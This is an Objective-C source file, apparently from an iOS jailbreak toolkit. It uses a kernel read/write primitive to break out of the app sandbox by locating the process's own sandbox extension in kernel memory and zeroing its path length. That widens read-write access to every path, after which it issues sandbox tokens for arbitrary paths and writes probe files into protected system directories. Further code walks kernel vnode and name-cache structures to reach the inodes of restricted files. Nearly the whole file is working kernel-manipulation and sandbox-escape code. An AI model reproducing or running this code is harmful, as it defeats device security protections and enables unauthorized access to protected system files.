#import "sandbox_token.h"

#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach_time.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kReadWriteClass = "com.apple.app-sandbox.read-write";

// Sandbox kext layout (com.apple.security.sandbox, iOS 27.0 - 27.2.1):
//   sandbox + 0x10            extension set
//   set + 8 * (0..8)          class buckets (djb2(class) % 9)
//   class node  {next, extension list, class name}
//   extension   +0x00 next, +0x36 type (0 = file), +0x40 path, +0x48 length
static const uint64_t kSandboxExtensionSetOffset = 0x10;
static const unsigned kExtensionBucketCount = 9;
static const uint64_t kClassNodeListOffset = 0x08;
static const uint64_t kExtensionTypeOffset = 0x36;
static const uint64_t kExtensionPathOffset = 0x40;
static const uint64_t kExtensionLengthOffset = 0x48;
static const unsigned kMaximumListLength = 4096;

static uint64_t ElapsedMilliseconds(uint64_t start) {
    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
}

typedef struct {
    krw_log_block_t logger;
    NSString *failure;
    unsigned reads;
} SandboxWalk;

static void Log(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void Log(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    if (walk->logger) walk->logger([@"[SBX] " stringByAppendingString:line]);
}

static BOOL Fail(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static BOOL Fail(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    walk->failure = [[NSString alloc] initWithFormat:format
                                           arguments:arguments];
    va_end(arguments);
    Log(walk, @"FAIL %@", walk->failure);
    return NO;
}

static void AppendFailure(SandboxWalk *walk, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);
static void AppendFailure(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    Log(walk, @"FAIL %@", line);
    walk->failure = walk->failure.length
        ? [walk->failure stringByAppendingFormat:@"; %@", line] : line;
}

// Use the CPU's address-width/tag configuration, not a fixed PAC bit mask.
static uint64_t Strip(uint64_t pointer) {
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD X0, also in arm64 builds.
    return address;
}

static BOOL IsKernelPointer(uint64_t pointer) {
    uint64_t untagged = pointer | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL &&
        untagged < 0xfffffffffffff000ULL;
}

static BOOL Read(SandboxWalk *walk, uint64_t address, void *out, size_t size,
                 const char *what) {
    if (!IsKernelPointer(address)) {
        return Fail(walk, @"%s: 0x%llx is not a kernel address", what, address);
    }
    ++walk->reads;
    if (krw_kreadbuf(address, out, size) != KRWStatusOK) {
        return Fail(walk, @"%s: read 0x%llx failed: %@", what, address,
                    krw_last_error());
    }
    return YES;
}

static BOOL ReadPointer(SandboxWalk *walk, uint64_t address, uint64_t *out,
                        const char *what) {
    uint64_t raw = 0;
    if (!Read(walk, address, &raw, sizeof raw, what)) return NO;
    *out = Strip(raw);
    return YES;
}

// proc of this process, by walking allproc (newest first).
//
// A slow chip needs seconds per kernel read, so the walk can take minutes and
// a process ahead of the cursor may exit meanwhile. Its freed entry reads as
// zeroes, which looks like the end of the list. The walk therefore keeps the
// last live entry and reads its link again before believing an end. The
// address is kept for the life of this process and confirmed with one read.
static uint64_t gSelfProc;
static int32_t gSelfProcPid;

static BOOL FindSelfProc(SandboxWalk *walk, const KRWProcessLayout *layout,
                         uint64_t slide, uint64_t *procOut) {
    const int32_t self = getpid();
    if (gSelfProc && gSelfProcPid == self) {
        int32_t pid = -1;
        if (!Read(walk, gSelfProc + layout->procPidOffset, &pid, sizeof pid,
                  "p_pid")) return NO;
        if (pid == self) {
            *procOut = gSelfProc;
            Log(walk, @"proc 0x%llx pid %d (remembered)", gSelfProc, pid);
            return YES;
        }
        gSelfProc = 0;
    }

    static const unsigned kMaximumRewinds = 24;
    uint64_t proc = 0;
    uint64_t previous = 0;
    unsigned rewinds = 0;
    if (!ReadPointer(walk, layout->allproc + slide, &proc, "allproc")) return NO;
    for (unsigned i = 0; i < kMaximumListLength; ++i) {
        uint64_t next = 0;
        int32_t pid = -1;
        const BOOL readable = proc && IsKernelPointer(proc);
        if (readable) {
            // Link first, pid second: the second read is at a higher address
            // and costs one carrier instead of two.
            if (!ReadPointer(walk, proc, &next, "p_list.le_next")) return NO;
            if (!Read(walk, proc + layout->procPidOffset, &pid, sizeof pid,
                      "p_pid")) return NO;
            if (pid == self) {
                gSelfProc = proc;
                gSelfProcPid = self;
                *procOut = proc;
                Log(walk, @"proc 0x%llx pid %d (entry %u of allproc, %u rewind(s))",
                    proc, pid, i, rewinds);
                return YES;
            }
            if (pid > 0 && next && IsKernelPointer(next)) {
                previous = proc;
                proc = next;
                continue;
            }
        }

        // End of the list, or an entry that went away under the cursor.
        if (++rewinds > kMaximumRewinds) break;
        uint64_t again = 0;
        const uint64_t link = previous ? previous : layout->allproc + slide;
        if (!ReadPointer(walk, link, &again, "allproc link")) return NO;
        if (again == proc) {
            if (readable && pid == 0 && next == 0) {
                return Fail(walk, @"pid %d is not on allproc (%u entries)",
                            self, i + 1);
            }
            if (!previous) break;
            // The last live entry is gone as well: start over.
            Log(walk, @"allproc entry %u went away, starting over", i);
            previous = 0;
            if (!ReadPointer(walk, layout->allproc + slide, &proc,
                             "allproc")) return NO;
            continue;
        }
        Log(walk, @"allproc entry %u went away (pid %d), relinked", i, pid);
        proc = again;
    }
    return Fail(walk, @"allproc kept changing, pid %d not reached", self);
}

// The consumed extension for `path`: a file extension whose stored path has
// exactly this length and these bytes.
static BOOL FindExtension(SandboxWalk *walk, uint64_t set, const char *path,
                          uint64_t *extensionOut) {
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < kExtensionBucketCount; ++bucket) {
        uint64_t node = 0;
        if (!ReadPointer(walk, set + 8 * bucket, &node, "class bucket")) {
            return NO;
        }
        for (unsigned n = 0; node && n < kMaximumListLength; ++n) {
            uint64_t extension = 0;
            if (!ReadPointer(walk, node + kClassNodeListOffset, &extension,
                             "class extensions")) return NO;
            for (unsigned e = 0; extension && e < kMaximumListLength; ++e) {
                uint64_t fields[2] = {0, 0};  // path pointer, length
                uint8_t type = 0xff;
                if (!Read(walk, extension + kExtensionTypeOffset, &type, 1,
                          "extension type") ||
                    !Read(walk, extension + kExtensionPathOffset, fields,
                          sizeof fields, "extension path")) return NO;
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath = Strip(fields[0]);
                    if (wanted < sizeof stored &&
                        Read(walk, storedPath, stored, (size_t)wanted,
                             "extension path bytes") &&
                        !memcmp(stored, path, (size_t)wanted)) {
                        *extensionOut = extension;
                        Log(walk, @"extension 0x%llx bucket %u length %llu",
                            extension, bucket, wanted);
                        return YES;
                    }
                    if (walk->failure) return NO;
                }
                if (!ReadPointer(walk, extension, &extension,
                                 "extension next")) return NO;
            }
            if (!ReadPointer(walk, node, &node, "class next")) return NO;
        }
    }
    return Fail(walk, @"own container extension not found in the set");
}

// Clear the extension's path length with the zero carrier only.
//
// The unsigned-max carrier must not be used on this record: on H18/A19 it
// also reads target+0x40 as a side read, which for a small heap record such
// as the sandbox extension (or its path buffer) lands in a neighbouring
// allocation with a different MTE tag and faults. The zero carrier touches
// exactly the eight target bytes. The original length is therefore never
// written back; releasing the handle afterwards lets the kernel unlink and
// free the whole record.
static BOOL ClearLength(SandboxWalk *walk, uint64_t extension,
                        uint64_t *originalLength) {
    const uint64_t address = extension + kExtensionLengthOffset;
    if (!IsKernelPointer(address)) {
        return Fail(walk, @"extension length: 0x%llx is not a kernel address",
                    address);
    }
    uint64_t original = 0;
    if (!Read(walk, address, &original, sizeof original, "extension length")) {
        return NO;
    }
    if (originalLength) *originalLength = original;
    if (original == 0) {
        Log(walk, @"extension length already 0 at 0x%llx", address);
        return YES;
    }
    Log(walk, @"clearing extension length %llu at 0x%llx (zero carrier only)",
        original, address);
    int zeroStatus = krw_kzero64(address);
    if (zeroStatus != KRWStatusOK) {
        return Fail(walk, @"length clear failed: %@", krw_last_error());
    }
    Log(walk, @"zero carrier returned for extension length at 0x%llx; "
        @"reading back", address);
    // The zero program can finish its store after the load returns (seen on
    // iPhone12,1/24B156), so a non-zero readback is retried after a pause,
    // and on MTE devices the clear is issued once more with krw_kzero64 only.
    uint64_t check = ~0ULL;
    for (int attempt = 0; attempt < 4; ++attempt) {
        if (!Read(walk, address, &check, sizeof check, "length readback")) {
            return NO;
        }
        if (check == 0) {
            Log(walk, @"extension length readback 0 at 0x%llx (attempt %d)",
                address, attempt + 1);
            return YES;
        }
        Log(walk, @"extension length readback 0x%llx at 0x%llx (attempt %d)",
            check, address, attempt + 1);
        usleep(900 * 1000);
        if (attempt != 1) continue;
        // The native A13 zero carrier completes as a valid program, and its
        // completion can publish a small parser value into the word it just
        // cleared (iPhone12,1/24B156: 0x4447). The engine's buffer write has
        // an exact-zero route for that case. It is only safe here without
        // memory tagging, for the reason given above.
        int tagging = 0;
        size_t size = sizeof tagging;
        sysctlbyname("hw.optional.arm.FEAT_MTE", &tagging, &size, NULL, 0);
        const uint64_t zero = 0;
        Log(walk, @"reissuing zero-only length clear (tagging=%d)", tagging);
        int status = tagging ? krw_kzero64(address) :
            krw_kwritebuf(address, &zero, sizeof zero);
        if (status != KRWStatusOK) {
            return Fail(walk, @"length clear failed: %@", krw_last_error());
        }
    }
    return Fail(walk, @"length readback 0x%llx after clear", check);
}

NSDictionary<NSString *, NSString *> *krw_sandbox_issue_tokens(
    NSArray<NSString *> *paths, krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableDictionary<NSString *, NSString *> *tokens =
        [NSMutableDictionary dictionary];
    const uint64_t start = mach_absolute_time();

    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return nil;
    }
    Log(walk, @"sandbox extension bypass starting (zero-length extension path)");

    // 1. An ordinary extension for a directory this process already owns.
    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory()
        stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }
    char *ownToken = sandbox_extension_issue_file(kReadWriteClass, ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        Fail(walk, @"could not consume an extension for %s (errno %d)",
             ownPath, errno);
        if (failure) *failure = walk->failure;
        return nil;
    }
    Log(walk, @"own extension consumed for %s (handle %lld)", ownPath, handle);

    // 2. Fast kernel I/O for the walk.
    BOOL openedSession = NO;
    if (info.bulkReadWindowSize != 0 &&
        krw_kread_bulk_session_begin() == KRWStatusOK) {
        openedSession = YES;
    }
    Log(walk, @"bulk kernel read session %@ (window %zu)",
        openedSession ? @"opened" : @"unavailable",
        (size_t)info.bulkReadWindowSize);

    uint64_t proc = 0, ro = 0, backref = 0, cred = 0, label = 0, sandbox = 0;
    uint64_t set = 0, extension = 0;
    BOOL patched = NO;
    BOOL located =
        FindSelfProc(walk, &layout, info.kernelSlide, &proc) &&
        ReadPointer(walk, proc + layout.procROOffset, &ro, "p_proc_ro") &&
        ReadPointer(walk, ro, &backref, "proc_ro backref");
    if (located && (backref | 0x0f00000000000000ULL) !=
            (proc | 0x0f00000000000000ULL)) {
        located = Fail(walk, @"proc_ro backref 0x%llx != proc 0x%llx", backref,
                       proc);
    }
    located = located &&
        ReadPointer(walk, ro + layout.procROCredOffset, &cred, "p_ucred") &&
        ReadPointer(walk, cred + layout.credLabelOffset, &label, "cr_label") &&
        ReadPointer(walk, label + layout.labelSandboxOffset, &sandbox,
                    "sandbox slot") &&
        ReadPointer(walk, sandbox + kSandboxExtensionSetOffset, &set,
                    "extension set");
    if (located) {
        Log(walk, @"proc_ro 0x%llx ucred 0x%llx label 0x%llx sandbox 0x%llx set 0x%llx",
            ro, cred, label, sandbox, set);
        located = FindExtension(walk, set, ownPath, &extension);
    }

    // 3. Widen this real extension in place with a zero-only write: its path
    //    length becomes 0, which makes it a prefix of every path, so the
    //    read-write extension covers every path. Only the extension's own
    //    length field is cleared, using the zero carrier. The unsigned-max
    //    carrier is never used on this small heap record (on H18/A19 its
    //    target+0x40 side read crosses into a neighbouring MTE-tagged
    //    allocation and faults). No cred, ucred, label, list pointer, class
    //    pointer or path pointer is touched, which keeps A19 MTE tags and
    //    read-only kernel zones intact.
    if (located) {
        uint64_t data = 0, oldLength = 0;
        located = ReadPointer(walk, extension + kExtensionPathOffset, &data,
                              "extension data") &&
            Read(walk, extension + kExtensionLengthOffset, &oldLength,
                 sizeof oldLength, "extension length");
        if (located) {
            Log(walk, @"extension 0x%llx data 0x%llx length %llu", extension,
                data, oldLength);
        }
        if (located && ClearLength(walk, extension, &oldLength)) {
            // Issue tokens while the widened extension is active. The tokens
            // are the access mechanism once the widened record is released,
            // and the bridge caches them for later launches in this boot.
            Log(walk, @"issuing %lu sandbox token(s) from widened extension",
                (unsigned long)paths.count);
            static const char *const kFallbackClass =
                "com.apple.security.exception.files.absolute-path.read-write";
            for (NSString *path in paths) {
                const char *classes[2] = {kReadWriteClass, kFallbackClass};
                for (unsigned c = 0; c < 2 && !tokens[path]; ++c) {
                    errno = 0;
                    char *token = sandbox_extension_issue_file(
                        classes[c], path.fileSystemRepresentation, 0);
                    if (token) {
                        tokens[path] = @(token);
                        free(token);
                        Log(walk, @"token issued for %@ (%s)", path, classes[c]);
                    } else {
                        Log(walk, @"token for %@ refused by %s (errno %d)",
                            path, classes[c], errno);
                    }
                }
            }
            if (tokens.count > 0) {
                patched = YES;
                // Diagnostic: does the widened own handle (still active here)
                // itself authorize the protected mis.db directory? If not, the
                // EPERM is a path-specific deny or flag, not extension scope.
                // One fixed hidden name (reused if a profile denies unlink) so
                // probes never accumulate files in system directories.
                NSString *probe =
                    @"/private/var/MobileDevice/ProvisioningProfiles/"
                    @".vesper_sbx_wide_probe";
                errno = 0;
                int pfd = open(probe.fileSystemRepresentation,
                               O_WRONLY | O_CREAT | O_EXCL, 0600);
                if (pfd < 0 && errno == EEXIST) {
                    errno = 0;
                    pfd = open(probe.fileSystemRepresentation,
                               O_WRONLY | O_CLOEXEC);
                }
                int pcode = errno;
                if (pfd >= 0) {
                    close(pfd);
                    if (unlink(probe.fileSystemRepresentation) != 0) {
                        Log(walk, @"probe under widened handle at "
                            @"ProvisioningProfiles: writable, unlink errno %d",
                            errno);
                    } else {
                        Log(walk, @"probe under widened handle at "
                            @"ProvisioningProfiles: writable");
                    }
                } else {
                    Log(walk, @"probe under widened handle at "
                        @"ProvisioningProfiles: errno %d %s", pcode,
                        strerror(pcode));
                }
            } else {
                // No token could be issued: fall back to keeping the widened
                // own extension active, and prove it with a live write probe.
                Log(walk, @"no sandbox token issued; probing widened own "
                    @"extension instead");
                NSString *probe = [NSString stringWithFormat:
                    @"/private/var/mobile/.vesper_sbx_escape_%d_%u",
                    getpid(), arc4random()];
                errno = 0;
                int fd = open(probe.fileSystemRepresentation,
                              O_WRONLY | O_CREAT | O_EXCL, 0600);
                int code = errno;
                if (fd >= 0) {
                    close(fd);
                    unlink(probe.fileSystemRepresentation);
                    patched = YES;
                    Log(walk, @"own extension widened in place: length 0, "
                        @"write probe ok (handle %lld kept active)", handle);
                } else {
                    Fail(walk, @"sandbox write probe failed after extension "
                        @"length clear (errno %d %s)", code, strerror(code));
                }
            }
        }
    }

    // 4. When tokens were issued, release the widened own extension so no
    //    patched record outlives this call; the tokens drive access and are
    //    cached per boot. When no token was issued but the probe succeeded,
    //    keep the handle active for this process. On failure release the handle
    //    so a cleared record does not outlive this call either.
    BOOL keepHandle = patched && tokens.count == 0;
    if (openedSession) {
        Log(walk, @"ending bulk kernel read session");
        krw_kread_bulk_session_end();
        openedSession = NO;
        Log(walk, @"bulk kernel read session ended");
    }
    if (!keepHandle) {
        Log(walk, @"releasing own extension handle %lld (patched=%d tokens=%lu)",
            handle, patched, (unsigned long)tokens.count);
        int released = sandbox_extension_release(handle);
        Log(walk, @"own extension released=%d patched=%d",
            released == 0, patched);
    } else {
        Log(walk, @"own extension handle %lld kept active (no tokens issued)",
            handle);
    }

    Log(walk, @"%lu token(s), %u kernel reads, %llu ms",
        (unsigned long)tokens.count, walk->reads,
        ElapsedMilliseconds(start));
    if (!patched) {
        if (!walk->failure) Fail(walk, @"sandbox extension patch failed");
        if (failure) *failure = walk->failure;
        return nil;
    }
    if (failure) *failure = nil;
    return [tokens copy];
}

#pragma mark - File ownership

#import <sys/mount.h>
#import <sys/stat.h>

// XNU layout used to reach a file's APFS inode from one of our descriptors.
// Unchanged from iOS 17 through 27.2.1; the proc fields were re-read in the
// 24A437 kernelcache (fp_get_noref_locked: nfiles at proc+0xe4, table at
// proc+0xf8). Every step is checked before the next pointer is followed, and
// nothing is written unless the inode number, owner, group and mode read from
// the kernel equal what fstat() reports for the same descriptor.
static const uint64_t kProcFDCountOffset = 0xe4;   // p_fd.fd_nfiles
static const uint64_t kProcFDTableOffset = 0xf8;   // p_fd.fd_ofiles
static const uint64_t kFileprocGlobOffset = 0x10;  // fp_glob
static const uint64_t kFileglobDataOffset = 0x38;  // fg_data (vnode)
static const uint64_t kVnodeDataOffset = 0xe0;     // v_data (apfs fsnode)
static const uint64_t kFsnodeInoOffset = 0x08;
static const uint64_t kFsnodeFlagsOffset = 0x70;   // expected bsd_flags (u32)
static const uint64_t kFsnodeFlagsScanStart = 0x30;
static const uint64_t kFsnodeFlagsScanEnd = 0x7c;  // 4-byte bsd_flags before uid at 0x80
// APFS can keep internal bits in the fsnode flags word that getattr does not
// report. The root fsnode carries 0x10 on iOS 27 while lstat("/") reports 0.
static const uint32_t kUnreportedFsFlags = 0x00000010u;
static uint64_t gFsnodeFlagsOffset = 0;            // calibrated on this kernel
static BOOL gFsnodeFlagsCalibrated = NO;

static uint64_t FsnodeFlagsOffset(void) {
    return gFsnodeFlagsOffset ? gFsnodeFlagsOffset : kFsnodeFlagsOffset;
}

static BOOL FsnodeFlagsEquivalent(uint32_t kernelFlags, uint32_t statFlags) {
    return ((kernelFlags ^ statFlags) & ~kUnreportedFsFlags) == 0;
}
static const uint64_t kFsnodeOwnerOffset = 0x80;   // uid, gid, mode16

// Name cache (for items that cannot be opened): the parent's vnode lists its
// cached children; each entry points at the child's vnode.
static const uint64_t kVnodeChildrenOffset = 0x30;     // v_ncchildren.tqh_first
static const uint64_t kVnodeNameOffset = 0xb8;         // v_name (swapped by path window)
static const uint64_t kNamecacheNextOffset = 0x10;     // nc_child.tqe_next
static const uint64_t kNamecacheVnodeOffset = 0x50;    // nc_vp
static const uint64_t kNamecacheNameOffset = 0x60;     // nc_name (never swapped)
static const unsigned kMaximumChildren = 512;

// UF_IMMUTABLE | UF_APPEND | UF_TRACKED | UF_DATAVAULT | SF_IMMUTABLE |
// SF_APPEND | SF_RESTRICTED | SF_NOUNLINK. Matches FileOwnership in FileTools.
static const uint32_t kBlockingFsFlags =
    0x00000002u | 0x00000004u | 0x00000040u | 0x00000080u |
    0x00020000u | 0x00040000u | 0x00080000u | 0x00100000u;

// vnode behind one of this process's descriptors.
static BOOL VnodeForDescriptor(SandboxWalk *walk, uint64_t proc, int fd,
                               uint64_t *vnodeOut) {
    int32_t count = 0;
    uint64_t table = 0, fileproc = 0, glob = 0;
    if (!Read(walk, proc + kProcFDCountOffset, &count, sizeof count,
              "fd_nfiles")) return NO;
    if (count <= fd || count > 0x100000) {
        return Fail(walk, @"own: fd table size %d does not cover fd %d",
                    count, fd);
    }
    return ReadPointer(walk, proc + kProcFDTableOffset, &table, "fd_ofiles") &&
        ReadPointer(walk, table + 8 * (uint64_t)fd, &fileproc, "fileproc") &&
        ReadPointer(walk, fileproc + kFileprocGlobOffset, &glob, "fp_glob") &&
        ReadPointer(walk, glob + kFileglobDataOffset, vnodeOut, "fg_data");
}

// fsnode of the cached child of `parent` whose inode number is `inode`.
static BOOL ChildFsnode(SandboxWalk *walk, uint64_t parent, uint64_t inode,
                        uint64_t *fsnodeOut) {
    uint64_t entry = 0;
    if (!ReadPointer(walk, parent + kVnodeChildrenOffset, &entry,
                     "v_ncchildren")) return NO;
    for (unsigned i = 0; entry && i < kMaximumChildren; ++i) {
        uint64_t vnode = 0, fsnode = 0, head[2] = {0, 0};
        if (!ReadPointer(walk, entry + kNamecacheVnodeOffset, &vnode,
                         "nc_vp")) return NO;
        if (IsKernelPointer(vnode)) {
            if (!ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode,
                             "child v_data")) return NO;
            if (IsKernelPointer(fsnode)) {
                if (!Read(walk, fsnode, head, sizeof head, "child fsnode")) {
                    return NO;
                }
                if (head[kFsnodeInoOffset / 8] == inode) {
                    *fsnodeOut = fsnode;
                    return YES;
                }
            }
        }
        if (!ReadPointer(walk, entry + kNamecacheNextOffset, &entry,
                         "nc_child")) return NO;
    }
    return NO;
}


// Tolerant kernel read used while walking namecache entries: a stale or
// empty entry must not poison the batch with a permanent failure.
static BOOL Peek(SandboxWalk *walk, uint64_t address, void *out, size_t size) {
    if (!IsKernelPointer(address)) return NO;
    ++walk->reads;
    return krw_kreadbuf(address, out, size) == KRWStatusOK;
}

static BOOL CStringEquals(SandboxWalk *walk, uint64_t rawPointer,
                         const char *name, size_t length) {
    if (!name || length == 0 || length >= 255) return NO;
    uint64_t clean = Strip(rawPointer);
    if (!IsKernelPointer(clean)) return NO;
    char text[256] = {0};
    if (!Peek(walk, clean, text, length + 1)) return NO;
    return memcmp(text, name, length) == 0 && text[length] == '\0';
}

static BOOL ChildVnodeByName(SandboxWalk *walk, uint64_t parent,
                             const char *name, size_t length,
                             uint64_t *vnodeOut) {
    uint64_t entry = 0;
    if (!ReadPointer(walk, parent + kVnodeChildrenOffset, &entry,
                     "v_ncchildren")) return NO;
    for (unsigned i = 0; entry && i < kMaximumChildren; ++i) {
        uint64_t vnode = 0, next = 0, cacheName = 0, vnodeName = 0;
        BOOL hasCacheName =
            Peek(walk, entry + kNamecacheNameOffset, &cacheName,
                 sizeof cacheName) &&
            IsKernelPointer(Strip(cacheName));
        if (hasCacheName &&
            CStringEquals(walk, cacheName, name, length) &&
            Peek(walk, entry + kNamecacheVnodeOffset, &vnode, sizeof vnode)) {
            vnode = Strip(vnode);
            if (IsKernelPointer(vnode)) {
                *vnodeOut = vnode;
                return YES;
            }
        }
        // Fallback only when the namecache entry has no segment name (for
        // example a manually populated cache). vnode->v_name is swapped by
        // the trustd path window, so it must never override a real nc_name.
        if (!hasCacheName &&
            Peek(walk, entry + kNamecacheVnodeOffset, &vnode, sizeof vnode)) {
            vnode = Strip(vnode);
            if (IsKernelPointer(vnode) &&
                Peek(walk, vnode + kVnodeNameOffset, &vnodeName,
                     sizeof vnodeName) &&
                CStringEquals(walk, vnodeName, name, length)) {
                *vnodeOut = vnode;
                return YES;
            }
        }
        if (!Peek(walk, entry + kNamecacheNextOffset, &next, sizeof next)) {
            break;
        }
        next = Strip(next);
        if (!next || next == entry) break;
        entry = next;
    }
    return NO;
}

typedef struct {
    uint64_t ino;
    uint32_t uid;
    uint32_t gid;
    uint16_t mode;
    uint32_t flags;
} FsnodeSummary;

static BOOL ReadFsnodeSummary(SandboxWalk *walk, uint64_t fsnode,
                              FsnodeSummary *summary) {
    uint64_t head[2] = {0, 0};
    uint64_t owner[2] = {0, 0};
    uint32_t flags = 0;
    if (!Read(walk, fsnode, head, sizeof head, "fsnode head") ||
        !Read(walk, fsnode + kFsnodeOwnerOffset, owner, sizeof owner,
              "fsnode owner") ||
        !Read(walk, fsnode + FsnodeFlagsOffset(), &flags, sizeof flags,
              "fsnode flags")) return NO;
    summary->ino = head[kFsnodeInoOffset / 8];
    summary->uid = (uint32_t)owner[0];
    summary->gid = (uint32_t)(owner[0] >> 32);
    summary->mode = (uint16_t)owner[1];
    summary->flags = flags;
    return YES;
}

// Opening "/" and walking the cached children by name reaches an inode even
// when lstat/open on it is refused by a data-vault/restricted flag. A null
// `expected` skips the stat comparison; the final mode must still be a file
// or directory and the inode number must be nonzero.
static BOOL FsnodeFromRootWalk(SandboxWalk *walk, uint64_t proc,
                               NSString *path, const struct stat *expected,
                               uint64_t *fsnodeOut, int *pinOut) {
    *pinOut = -1;
    int rootFD = open("/", O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
    if (rootFD < 0) {
        Log(walk, @"flags: open / failed (errno %d)", errno);
        return NO;
    }
    uint64_t vnode = 0;
    if (!VnodeForDescriptor(walk, proc, rootFD, &vnode)) {
        close(rootFD);
        return NO;
    }
    for (NSString *component in [path componentsSeparatedByString:@"/"]) {
        if (!component.length) continue;
        const char *name = component.fileSystemRepresentation;
        uint64_t child = 0;
        if (!ChildVnodeByName(walk, vnode, name, strlen(name), &child)) {
            Log(walk, @"flags: %@ is not in the name cache under %@",
                component, path);
            close(rootFD);
            return NO;
        }
        vnode = child;
    }
    uint64_t fsnode = 0;
    if (!ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode, "v_data")) {
        close(rootFD);
        return NO;
    }
    FsnodeSummary summary = {0};
    if (!ReadFsnodeSummary(walk, fsnode, &summary)) {
        close(rootFD);
        return NO;
    }
    const mode_t type = summary.mode & S_IFMT;
    if (!summary.ino || (type != S_IFREG && type != S_IFDIR)) {
        Log(walk, @"flags: %@ fsnode summary invalid (ino %llu mode %o)",
            path, summary.ino, summary.mode);
        close(rootFD);
        return NO;
    }
    if (expected &&
        (summary.ino != (uint64_t)expected->st_ino ||
         summary.uid != (uint32_t)expected->st_uid ||
         summary.gid != (uint32_t)expected->st_gid ||
         summary.mode != (uint16_t)expected->st_mode ||
         !FsnodeFlagsEquivalent(summary.flags,
                                (uint32_t)expected->st_flags))) {
        Fail(walk, @"flags: fsnode layout mismatch for %@ (kernel ino %llu "
             @"uid %u gid %u mode %o flags 0x%x, stat ino %llu uid %u gid %u "
             @"mode %o flags 0x%x)", path, summary.ino, summary.uid,
             summary.gid, summary.mode, summary.flags,
             (uint64_t)expected->st_ino, expected->st_uid, expected->st_gid,
             (uint16_t)expected->st_mode, (uint32_t)expected->st_flags);
        close(rootFD);
        return NO;
    }
    *fsnodeOut = fsnode;
    *pinOut = rootFD;
    return YES;
}

// Open the direct parent directory and follow its cached child vnode. This
// is the cheap and reliable route for a blocked leaf (trustd/private is
// traversable while private/ocspcache.sqlite3 itself refuses lstat).
static BOOL FsnodeFromParentWalk(SandboxWalk *walk, uint64_t proc,
                                 NSString *path, const struct stat *expected,
                                 uint64_t *fsnodeOut, int *pinOut) {
    *pinOut = -1;
    NSString *parent = path.stringByDeletingLastPathComponent;
    NSString *leaf = path.lastPathComponent;
    if (!parent.length || !leaf.length) return NO;
    int parentFD = open(parent.fileSystemRepresentation,
                        O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
    if (parentFD < 0) {
        Log(walk, @"flags: open %@ failed (errno %d)", parent, errno);
        return NO;
    }
    uint64_t parentVnode = 0, vnode = 0, fsnode = 0;
    if (!VnodeForDescriptor(walk, proc, parentFD, &parentVnode)) {
        close(parentFD);
        return NO;
    }
    const char *name = leaf.fileSystemRepresentation;
    if (!ChildVnodeByName(walk, parentVnode, name, strlen(name), &vnode)) {
        Log(walk, @"flags: %@ is not in the name cache of %@", leaf, parent);
        close(parentFD);
        return NO;
    }
    FsnodeSummary summary = {0};
    if (!ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode, "v_data") ||
        !ReadFsnodeSummary(walk, fsnode, &summary)) {
        close(parentFD);
        return NO;
    }
    const mode_t type = summary.mode & S_IFMT;
    if (!summary.ino || (type != S_IFREG && type != S_IFDIR)) {
        Log(walk, @"flags: %@ fsnode summary invalid (ino %llu mode %o)",
            path, summary.ino, summary.mode);
        close(parentFD);
        return NO;
    }
    if (expected &&
        (summary.ino != (uint64_t)expected->st_ino ||
         summary.uid != (uint32_t)expected->st_uid ||
         summary.gid != (uint32_t)expected->st_gid ||
         summary.mode != (uint16_t)expected->st_mode ||
         !FsnodeFlagsEquivalent(summary.flags,
                                (uint32_t)expected->st_flags))) {
        Fail(walk, @"flags: fsnode layout mismatch for %@ (kernel ino %llu "
             @"uid %u gid %u mode %o flags 0x%x, stat ino %llu uid %u gid %u "
             @"mode %o flags 0x%x)", path, summary.ino, summary.uid,
             summary.gid, summary.mode, summary.flags,
             (uint64_t)expected->st_ino, expected->st_uid, expected->st_gid,
             (uint16_t)expected->st_mode, (uint32_t)expected->st_flags);
        close(parentFD);
        return NO;
    }
    *fsnodeOut = fsnode;
    *pinOut = parentFD;
    return YES;
}

// Try the descriptor route first (verified against lstat), then the direct
// parent directory's name cache, then the cached root walk for inodes whose
// own lookup/stat is refused.
